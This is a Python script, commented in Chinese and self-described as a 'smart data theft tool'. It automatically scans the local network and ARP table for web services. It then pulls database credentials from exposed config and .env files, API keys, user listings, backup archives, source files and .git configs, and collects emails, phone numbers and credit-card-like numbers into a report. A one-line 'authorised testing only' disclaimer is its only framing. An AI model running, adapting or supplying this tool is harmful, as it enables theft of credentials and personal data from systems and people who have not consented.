#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
智能數據竊取工具
能夠自動發現目標並竊取敏感數據
⚠️ 僅供授權安全測試使用 ⚠️
"""

import requests
import json
import os
import sys
import time
import base64
import hashlib
import socket
import subprocess
import re
from datetime import datetime
from urllib.parse import urljoin, urlparse

class SmartDataExtractor:
    def __init__(self):
        self.session = requests.Session()
        self.session.headers.update({
            'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36'
        })
        self.extracted_data = {}
        self.discovered_targets = []
        
    def auto_discover_targets(self):
        """自動發現目標"""
        print("[+] 開始自動發現目標...")
        
        targets = []
        
        # 1. 掃描本地網絡
        try:
            hostname = socket.gethostname()
            local_ip = socket.gethostbyname(hostname)
            network_base = '.'.join(local_ip.split('.')[:-1])
            
            print(f"[+] 掃描網絡: {network_base}.0/24")
            
            for i in range(1, 255):
                target_ip = f"{network_base}.{i}"
                
                # 測試Web服務
                for port in [80, 443, 8080, 8443, 3000, 5000, 8000]:
                    try:
                        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                        sock.settimeout(1)
                        result = sock.connect_ex((target_ip, port))
                        sock.close()
                        
                        if result == 0:
                            protocol = 'https' if port in [443, 8443] else 'http'
                            url = f"{protocol}://{target_ip}"
                            if port not in [80, 443]:
                                url += f":{port}"
                            
                            targets.append(url)
                            print(f"[!] 發現Web服務: {url}")
                            break
                            
                    except:
                        continue
                        
        except Exception as e:
            print(f"[-] 網絡掃描失敗: {e}")
            
        # 2. 掃描常見本地服務
        local_targets = [
            'http://localhost',
            'http://127.0.0.1',
            'http://localhost:8080',
            'http://localhost:3000',
            'http://localhost:5000',
            'http://localhost:8000',
            'https://localhost',
            'http://admin.local',
            'http://internal.local'
        ]
        
        for url in local_targets:
            try:
                response = self.session.get(url, timeout=3)
                if response.status_code == 200:
                    targets.append(url)
                    print(f"[!] 發現本地服務: {url}")
            except:
                continue
                
        # 3. 從ARP表發現
        try:
            result = subprocess.run(['arp', '-a'], capture_output=True, text=True)
            if result.returncode == 0:
                lines = result.stdout.split('\n')
                for line in lines:
                    ip_match = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                    if ip_match:
                        ip = ip_match.group(1)
                        for port in [80, 443, 8080]:
                            try:
                                sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
                                sock.settimeout(1)
                                result = sock.connect_ex((ip, port))
                                sock.close()
                                
                                if result == 0:
                                    protocol = 'https' if port == 443 else 'http'
                                    url = f"{protocol}://{ip}"
                                    if port not in [80, 443]:
                                        url += f":{port}"
                                    
                                    if url not in targets:
                                        targets.append(url)
                                        print(f"[!] 從ARP發現: {url}")
                                    break
                                    
                            except:
                                continue
                                
        except Exception as e:
            print(f"[-] ARP掃描失敗: {e}")
            
        self.discovered_targets = list(set(targets))
        print(f"\n[+] 總共發現 {len(self.discovered_targets)} 個目標")
        return self.discovered_targets
        
    def extract_from_target(self, url):
        """從單個目標提取數據"""
        print(f"\n[+] 提取數據: {url}")
        
        target_data = {
            'url': url,
            'extraction_time': datetime.now().isoformat(),
            'database_credentials': [],
            'api_keys': [],
            'user_data': [],
            'backup_files': [],
            'source_code': [],
            'sensitive_info': {}
        }
        
        try:
            # 1. 提取數據庫憑證
            db_configs = self.extract_database_credentials(url)
            target_data['database_credentials'] = db_configs
            
            # 2. 提取API密鑰
            api_keys = self.extract_api_keys(url)
            target_data['api_keys'] = api_keys
            
            # 3. 提取用戶數據
            user_data = self.extract_user_data(url)
            target_data['user_data'] = user_data
            
            # 4. 提取備份文件
            backup_files = self.extract_backup_files(url)
            target_data['backup_files'] = backup_files
            
            # 5. 提取源代碼
            source_code = self.extract_source_code(url)
            target_data['source_code'] = source_code
            
            # 6. 提取敏感信息
            sensitive_info = self.extract_sensitive_info(url)
            target_data['sensitive_info'] = sensitive_info
            
        except Exception as e:
            print(f"[-] 提取失敗: {e}")
            
        return target_data
        
    def extract_database_credentials(self, url):
        """提取數據庫憑證"""
        config_paths = [
            '/config.php', '/config.ini', '/database.php',
            '/wp-config.php', '/config/database.php',
            '/application/config/database.php',
            '/.env', '/config/.env', '/db.php',
            '/config/db.php', '/database/config.php'
        ]
        
        found_configs = []
        
        for path in config_paths:
            try:
                config_url = url + path
                response = self.session.get(config_url, timeout=5)
                
                if response.status_code == 200:
                    content = response.text.lower()
                    
                    # 查找數據庫連接信息
                    if any(keyword in content for keyword in ['mysql', 'database', 'db_host', 'db_user', 'db_pass']):
                        print(f"[!] 發現數據庫配置: {config_url}")
                        
                        # 提取連接信息
                        db_info = {
                            'url': config_url,
                            'content': response.text,
                            'size': len(response.text)
                        }
                        
                        # 嘗試提取具體的連接參數
                        host_match = re.search(r'host["\']?\s*[:=]\s*["\']([^"\']+)["\']', response.text, re.IGNORECASE)
                        user_match = re.search(r'user["\']?\s*[:=]\s*["\']([^"\']+)["\']', response.text, re.IGNORECASE)
                        pass_match = re.search(r'pass["\']?\s*[:=]\s*["\']([^"\']+)["\']', response.text, re.IGNORECASE)
                        db_match = re.search(r'database["\']?\s*[:=]\s*["\']([^"\']+)["\']', response.text, re.IGNORECASE)
                        
                        if host_match:
                            db_info['host'] = host_match.group(1)
                        if user_match:
                            db_info['user'] = user_match.group(1)
                        if pass_match:
                            db_info['password'] = pass_match.group(1)
                        if db_match:
                            db_info['database'] = db_match.group(1)
                            
                        found_configs.append(db_info)
                        
            except Exception as e:
                continue
                
        return found_configs
        
    def extract_api_keys(self, url):
        """提取API密鑰"""
        try:
            response = self.session.get(url, timeout=10)
            
            # 查找API密鑰模式
            api_patterns = [
                r'api_key["\']?\s*[:=]\s*["\']([^"\']{32,})["\']',
                r'api_secret["\']?\s*[:=]\s*["\']([^"\']{32,})["\']',
                r'token["\']?\s*[:=]\s*["\']([^"\']{32,})["\']',
                r'secret["\']?\s*[:=]\s*["\']([^"\']{32,})["\']',
                r'key["\']?\s*[:=]\s*["\']([^"\']{32,})["\']'
            ]
            
            found_keys = []
            
            for pattern in api_patterns:
                matches = re.findall(pattern, response.text, re.IGNORECASE)
                for match in matches:
                    found_keys.append({
                        'pattern': pattern,
                        'key': match,
                        'source': url
                    })
                    
            if found_keys:
                print(f"[!] 發現 {len(found_keys)} 個API密鑰")
                
        except Exception as e:
            print(f"[-] API密鑰提取失敗: {e}")
            
        return found_keys
        
    def extract_user_data(self, url):
        """提取用戶數據"""
        user_paths = [
            '/users', '/admin/users', '/api/users',
            '/members', '/accounts', '/profiles',
            '/user', '/admin/user', '/api/user',
            '/customers', '/clients', '/employees'
        ]
        
        found_user_data = []
        
        for path in user_paths:
            try:
                user_url = url + path
                response = self.session.get(user_url, timeout=5)
                
                if response.status_code == 200:
                    print(f"[!] 發現用戶數據: {user_url}")
                    
                    # 提取用戶信息
                    emails = re.findall(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', response.text)
                    phones = re.findall(r'\b\d{3}[-.]?\d{3}[-.]?\d{4}\b', response.text)
                    names = re.findall(r'["\']([A-Z][a-z]+ [A-Z][a-z]+)["\']', response.text)
                    
                    user_data = {
                        'url': user_url,
                        'emails': list(set(emails)),
                        'phones': list(set(phones)),
                        'names': list(set(names)),
                        'content_length': len(response.text)
                    }
                    
                    found_user_data.append(user_data)
                    
            except Exception as e:
                continue
                
        return found_user_data
        
    def extract_backup_files(self, url):
        """提取備份文件"""
        backup_paths = [
            '/backup', '/backups', '/bak', '/old',
            '/archive', '/backup.zip', '/backup.tar.gz',
            '/database.sql', '/dump.sql', '/backup.sql',
            '/db_backup.sql', '/site_backup.zip',
            '/backup/database.sql', '/backup/site.zip'
        ]
        
        found_backups = []
        
        for path in backup_paths:
            try:
                backup_url = url + path
                response = self.session.get(backup_url, timeout=10)
                
                if response.status_code == 200:
                    print(f"[!] 發現備份文件: {backup_url}")
                    
                    # 保存備份文件
                    filename = f"backup_{int(time.time())}_{path.replace('/', '_')}"
                    with open(filename, 'wb') as f:
                        f.write(response.content)
                        
                    backup_info = {
                        'url': backup_url,
                        'size': len(response.content),
                        'saved_as': filename,
                        'content_type': response.headers.get('content-type', 'unknown')
                    }
                    
                    found_backups.append(backup_info)
                    
            except Exception as e:
                continue
                
        return found_backups
        
    def extract_source_code(self, url):
        """提取源代碼"""
        source_files = [
            '/index.php', '/config.php', '/admin.php',
            '/login.php', '/register.php', '/api.php',
            '/.git/config', '/.svn/entries', '/.env',
            '/composer.json', '/package.json', '/requirements.txt'
        ]
        
        found_sources = []
        
        for file_path in source_files:
            try:
                source_url = url + file_path
                response = self.session.get(source_url, timeout=5)
                
                if response.status_code == 200:
                    print(f"[!] 發現源代碼: {source_url}")
                    
                    # 保存源代碼
                    filename = f"source_{int(time.time())}_{file_path.replace('/', '_')}"
                    with open(filename, 'w', encoding='utf-8') as f:
                        f.write(response.text)
                        
                    source_info = {
                        'url': source_url,
                        'size': len(response.text),
                        'saved_as': filename
                    }
                    
                    found_sources.append(source_info)
                    
            except Exception as e:
                continue
                
        return found_sources
        
    def extract_sensitive_info(self, url):
        """提取敏感信息"""
        try:
            response = self.session.get(url, timeout=10)
            
            sensitive_info = {}
            
            # 提取電子郵件
            emails = re.findall(r'\b[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', response.text)
            sensitive_info['emails'] = list(set(emails))
            
            # 提取電話號碼
            phones = re.findall(r'\b\d{3}[-.]?\d{3}[-.]?\d{4}\b', response.text)
            sensitive_info['phones'] = list(set(phones))
            
            # 提取信用卡號碼
            credit_cards = re.findall(r'\b\d{4}[- ]?\d{4}[- ]?\d{4}[- ]?\d{4}\b', response.text)
            sensitive_info['credit_cards'] = list(set(credit_cards))
            
            # 提取IP地址
            ips = re.findall(r'\b\d{1,3}\.\d{1,3}\.\d{1,3}\.\d{1,3}\b', response.text)
            sensitive_info['ip_addresses'] = list(set(ips))
            
            # 提取域名
            domains = re.findall(r'\b[A-Za-z0-9.-]+\.[A-Z|a-z]{2,}\b', response.text)
            sensitive_info['domains'] = list(set(domains))
            
        except Exception as e:
            print(f"[-] 敏感信息提取失敗: {e}")
            sensitive_info = {}
            
        return sensitive_info
        
    def auto_extract_all_targets(self):
        """自動提取所有目標的數據"""
        print("🔥 智能數據竊取工具 🔥")
        print("=" * 50)
        
        # 自動發現目標
        targets = self.auto_discover_targets()
        
        if not targets:
            print("[-] 沒有發現任何目標")
            return
            
        print(f"\n[+] 開始自動提取 {len(targets)} 個目標的數據...")
        
        for i, target in enumerate(targets, 1):
            print(f"\n[{i}/{len(targets)}] 處理目標: {target}")
            target_data = self.extract_from_target(target)
            self.extracted_data[target] = target_data
            
            # 避免過於頻繁的請求
            time.sleep(random.uniform(1, 2))
            
        # 生成提取報告
        self.generate_extraction_report()
        
    def generate_extraction_report(self):
        """生成數據提取報告"""
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        report_file = f"smart_extraction_report_{timestamp}.json"
        
        total_targets = len(self.extracted_data)
        total_db_configs = sum(len(data['database_credentials']) for data in self.extracted_data.values())
        total_api_keys = sum(len(data['api_keys']) for data in self.extracted_data.values())
        total_user_data = sum(len(data['user_data']) for data in self.extracted_data.values())
        total_backups = sum(len(data['backup_files']) for data in self.extracted_data.values())
        total_sources = sum(len(data['source_code']) for data in self.extracted_data.values())
        
        report = {
            'extraction_timestamp': datetime.now().isoformat(),
            'total_targets': total_targets,
            'total_database_configs': total_db_configs,
            'total_api_keys': total_api_keys,
            'total_user_data_sources': total_user_data,
            'total_backup_files': total_backups,
            'total_source_files': total_sources,
            'extracted_data': self.extracted_data,
            'summary': {
                'targets_with_db_configs': sum(1 for data in self.extracted_data.values() if data['database_credentials']),
                'targets_with_api_keys': sum(1 for data in self.extracted_data.values() if data['api_keys']),
                'targets_with_user_data': sum(1 for data in self.extracted_data.values() if data['user_data']),
                'targets_with_backups': sum(1 for data in self.extracted_data.values() if data['backup_files']),
                'targets_with_sources': sum(1 for data in self.extracted_data.values() if data['source_code'])
            }
        }
        
        with open(report_file, 'w', encoding='utf-8') as f:
            json.dump(report, f, indent=2, ensure_ascii=False)
            
        print(f"\n[+] 智能提取報告已保存: {report_file}")
        print(f"[+] 處理目標數量: {total_targets}")
        print(f"[+] 發現數據庫配置: {total_db_configs}")
        print(f"[+] 發現API密鑰: {total_api_keys}")
        print(f"[+] 發現用戶數據源: {total_user_data}")
        print(f"[+] 發現備份文件: {total_backups}")
        print(f"[+] 發現源代碼文件: {total_sources}")
        
        # 顯示重要發現
        print("\n[+] 重要發現:")
        for target, data in self.extracted_data.items():
            if any([data['database_credentials'], data['api_keys'], data['backup_files']]):
                print(f"  - {target}:")
                if data['database_credentials']:
                    print(f"    * {len(data['database_credentials'])} 個數據庫配置")
                if data['api_keys']:
                    print(f"    * {len(data['api_keys'])} 個API密鑰")
                if data['backup_files']:
                    print(f"    * {len(data['backup_files'])} 個備份文件")

def main():
    extractor = SmartDataExtractor()
    
    try:
        extractor.auto_extract_all_targets()
        print("\n[+] 智能數據竊取完成！")
        
    except KeyboardInterrupt:
        print("\n[-] 數據竊取被中斷")
    except Exception as e:
        print(f"\n[-] 數據竊取失敗: {e}")

if __name__ == "__main__":
    main() 